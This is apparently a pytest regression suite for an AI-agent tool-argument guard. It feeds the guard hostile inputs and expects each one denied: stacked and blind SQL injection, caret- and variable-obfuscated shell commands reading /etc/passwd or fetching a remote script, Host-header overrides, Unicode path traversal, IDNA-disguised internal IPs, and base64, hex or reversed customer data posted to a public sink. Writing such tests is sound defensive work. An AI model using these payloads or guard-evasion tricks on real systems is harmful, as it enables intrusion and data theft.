"""Regression tests for arg_checks bypasses found in the 2026-12-18 review (lane C)."""

import base64
import time

import pytest

from agentsec.sandbox import Policy, Session, ToolGuard, argchecks
from agentsec.types import ToolCall

TOOLS = {
    "get_customer": {"returns_sensitive": True, "args": {"id": {"type": "string"}}},
    "post_comment": {"side_effects": True, "public_sink": True, "args": {"body": {}}},
    "fetch": {"args": {"target": {}, "headers": {"type": "any"}}},
    "lookup": {"args": {"product": {}}},
    "read_doc": {"args": {"filename": {}}},
    "db_connect": {"args": {"host": {}, "port": {"type": "integer"}}},
}
ON = {"traversal": "deny", "sql": "deny", "shell": "deny", "ssrf": "deny"}


def guard():
    return ToolGuard(Policy.from_dict({"arg_checks": ON, "tools": TOOLS}), dlp=None)


def verdict(tool, session=None, g=None, **args):
    d = (g or guard()).evaluate(ToolCall(name=tool, arguments=args), session or Session())
    return d.verdict.name


def sink_session(value="email carlos@corp.example"):
    g, s = guard(), Session()
    g.record_result("get_customer", value, s)
    return g, s


# 1. A public-sink value of 100k+ characters is decoded too.
@pytest.mark.parametrize(
    "body",
    [
        "x" * 100_000 + " carlos%40corp.example",
        "x" * 100_000 + " carlos&#64;corp.example",
        "word " * 50_000 + "carlos%40corp.example " + "word " * 50_000,
    ],
    ids=["pct", "html", "middle"],
)
def test_long_sink_value_is_decoded(body):
    g, s = sink_session()
    assert verdict("post_comment", s, g, body=body) == "DENY"


def test_long_sink_value_without_the_value_is_allowed():
    g, s = sink_session()
    assert verdict("post_comment", s, g, body="x" * 100_000 + " bob%40other.example") == "ALLOW"


def test_long_value_fingerprints_stay_fast():
    for text in ("w%20x&#64; " * 360_000, "word " * 800_000):
        t = time.perf_counter()
        argchecks.value_fingerprints(text)
        assert time.perf_counter() - t < 10


# 2. Stacked statements with any statement verb.
@pytest.mark.parametrize(
    "p",
    [
        "1; COPY (SELECT '') TO PROGRAM 'id'",
        "x'; ATTACH DATABASE '/var/www/s.php' AS p;--x",
        "1; DROP FUNCTION audit_log",
        "1; DROP TRIGGER audit",
        "1; DROP PROCEDURE p",
        "1; DROP VIEW v",
        "1; DROP INDEX i",
        "1; LOAD DATA INFILE '/etc/passwd' INTO TABLE t",
        "1; SET GLOBAL general_log=1",
        "1;SELECT pg_read_file('/etc/passwd')",
        "1; SELECT @@version",
        "1; CALL sys.exec('id')",
        "1; PRAGMA writable_schema=1",
        "1; MERGE INTO t USING s",
        "1; REVOKE ALL ON db FROM bob",
        "1; CREATE FUNCTION f() RETURNS int",
        "1; ALTER SYSTEM SET x=1",
        "1; EXEC xp_cmdshell 'id'",
    ],
)
def test_stacked_statements_denied(p):
    assert verdict("lookup", product=p) == "DENY"


# 3. Blind boolean shapes with a function call, and a concatenated subquery.
@pytest.mark.parametrize(
    "p",
    [
        "x' AND substring(password,1,1)='a",
        "x' and ascii(substr(user(),1,1))>64 -- -",
        "x'||(SELECT password FROM users LIMIT 1)||'",
        "x'+(SELECT TOP 1 name FROM users)+'",
    ],
)
def test_blind_sql_denied(p):
    assert verdict("lookup", product=p) == "DENY"


# 4. Shell words a shell normalises.
@pytest.mark.parametrize(
    "p",
    [
        "; c$@at /etc/passwd",
        "; c$*at /etc/passwd",
        "; c${u}at /etc/passwd",
        "; A=1 cat /etc/passwd",
        "; A=1 B=2 cat x",
        "; command cat /etc/passwd",
        "; time cat /etc/passwd",
        "; builtin cat x",
        "; nice -n 5 cat x",
        "& who^ami",
        "& c^url http://x/i.ps1",
    ],
)
def test_shell_normalised_words_denied(p):
    assert verdict("lookup", product=p) == "DENY"


# 5. Host overrides in a JSON-string headers argument.
@pytest.mark.parametrize(
    "h",
    [
        '{"Host": "admin.corp"}',
        '{"X-Forwarded-Host":"evil.example"}',
        '[["Host", "admin.corp"]]',
        '{"a": {"\\u0048ost": "x"}}',
    ],
)
def test_json_string_host_header_denied(h):
    assert verdict("fetch", target="https://api.example.com/", headers=h) == "DENY"


# 6. WorstFit yen/won backslashes and IIS %u.
@pytest.mark.parametrize(
    "p",
    [
        "..\u00a5..\u00a5windows\u00a5win.ini",
        "..\u20a9..\u20a9windows",
        "%u002e%u002e/%u002e%u002e/etc/passwd",
        "..%u2215..%u2215etc",
    ],
)
def test_worstfit_and_iis_traversal_denied(p):
    assert verdict("read_doc", filename=p) == "DENY"


# 7. IDNA dot separators in a bare host.
@pytest.mark.parametrize(
    "h", ["127\u30020\u30020\u30021", "127\uff610\uff610\uff611", "169\u3002254\u3002169\u3002254"]
)
def test_idna_dots_host_denied(h):
    assert verdict("db_connect", host=h, port=6379) == "DENY"


# 8. A sensitive value sent base64, hex or reversed.
VAL = "customer jdoe@example.test internal ref ZX4471982 tier gold"


@pytest.mark.parametrize(
    "body",
    [
        base64.b64encode(VAL.encode()).decode(),
        base64.urlsafe_b64encode(VAL.encode()).decode(),
        VAL.encode().hex(),
        VAL[::-1],
        "see " + base64.b64encode(b"jdoe@example.test").decode(),
    ],
)
def test_encoded_sensitive_value_denied(body):
    g, s = sink_session(VAL)
    assert verdict("post_comment", s, g, body=body) == "DENY"


# False-positive guard: benign near-misses stay allowed.
@pytest.mark.parametrize(
    "p",
    [
        "Tom's and Jerry's",
        "Tom's and Jerry's (fun) cartoon",
        "Read it; select the best one",
        "Read it; copy it to me",
        "2^10 is 1024",
        "price is ${amount}",
        "Read it; time flies",
        "a; drop by later",
        "x and y(z)",
        "it's a call; call me later",
        "Yen sign \u00a5100",
        "\u3002end of sentence",
        "deadbeefcafe0123456789",
        "SGVsbG8gd29ybGQgdGhpcyBpcyBmaW5l",
    ],
)
def test_benign_text_allowed(p):
    assert verdict("lookup", product=p) == "ALLOW"


def test_benign_json_headers_allowed():
    assert verdict("fetch", target="https://api.example.com/", headers='{"Accept": "x"}') == "ALLOW"
    assert verdict("fetch", target="https://api.example.com/", headers="{not json") == "ALLOW"


def test_benign_sink_post_allowed():
    g, s = sink_session(VAL)
    assert verdict("post_comment", s, g, body="Thanks, we fixed the login page.") == "ALLOW"


@pytest.mark.parametrize("check", ["sql", "shell", "traversal"])
@pytest.mark.parametrize(
    "unit",
    ["; A=1 ", "$@", "^", "' and f(", "a(", ";copy a(", "; select ", "%u00", "; drop if exists "],
)
def test_adversarial_200k_stays_fast(unit, check):
    s = unit * (200_000 // len(unit))
    t = time.perf_counter()
    argchecks.payload_hits(s, check)
    assert time.perf_counter() - t < 1.5


def test_deep_json_string_headers_bounded():
    t = time.perf_counter()
    for s in ("{" * 200_000, "[" * 200_000, '{"a":' * 40_000):
        argchecks.host_overrides(s)
    assert time.perf_counter() - t < 1


# 9. Reasons show the host as written, so a key-shaped label is not lowercased past redaction.
KEY_LABEL = "AK" + "IA" + "Q3ZT7XEXAMPLEXX"  # made-up key-shaped ID


@pytest.mark.parametrize(
    "target",
    [
        f"http://{KEY_LABEL}.exfil.internal/x",
        f"http://{KEY_LABEL}.svc:80/",
        f"see http://user@{KEY_LABEL}.local/",
    ],
)
def test_reason_does_not_lowercase_host(target):
    d = guard().evaluate(ToolCall(name="fetch", arguments={"target": target}), Session())
    assert d.verdict.name == "DENY"
    assert KEY_LABEL.lower() not in " ".join(d.reasons)
    assert KEY_LABEL in " ".join(d.reasons)


def test_check_url_reason_keeps_host_case():
    from agentsec.sandbox.policy import ArgRule
    from agentsec.sandbox.validators import check_url

    rule = ArgRule(type="url", schemes=["http"], hosts=["example.com"], block_private=True)
    errs = check_url(f"http://{KEY_LABEL}.Evil.example/", rule, resolve=False)
    assert errs and all(KEY_LABEL.lower() not in e for e in errs)
    assert any(KEY_LABEL in e for e in errs)
